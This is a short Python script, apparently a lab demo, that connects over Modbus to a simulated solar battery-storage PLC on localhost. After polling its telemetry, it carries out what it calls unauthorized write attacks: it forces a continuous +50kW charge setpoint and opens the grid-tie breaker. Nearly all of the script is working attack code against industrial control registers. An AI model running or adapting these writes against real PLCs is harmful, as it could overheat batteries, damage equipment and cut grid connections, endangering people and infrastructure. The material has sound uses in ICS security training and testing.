import time
from pymodbus.client import ModbusTcpClient

client = ModbusTcpClient("127.0.0.1", port=5020)

if not client.connect():
    print("Failed to connect to Solar-BESS PLC on port 5020.")
    exit(1)

print("--- PHASE 1: Normal EMS Polling (FC 0x03) ---")
for _ in range(3):
    rr = client.read_holding_registers(address=0, count=5, slave=1)
    pv, soc, sp, brk, temp = rr.registers
    print(f"EMS Read -> PV: {pv}kW | SoC: {soc}% | Setpoint: {sp-50:+d}kW | Breaker: {brk} | Temp: {temp}C")
    time.sleep(2)

print("\n--- PHASE 2: Simulated Unauthorized Write Attack (FC 0x06) ---")
print("Injecting malicious +50kW continuous charge command (raw=100)...")
client.write_register(address=2, value=100, slave=1)

time.sleep(5)
rr = client.read_holding_registers(address=0, count=5, slave=1)
print(f"Post-Attack Telemetry -> SoC: {rr.registers[1]}% | Temp: {rr.registers[4]}C")

print("\n--- PHASE 3: Simulated Unauthorized Breaker Trip (FC 0x06) ---")
print("Forcing Grid-Tie Breaker OPEN (writing 0 to register 40004)...")
client.write_register(address=3, value=0, slave=1)

client.close()
print("Demo sequence complete.")
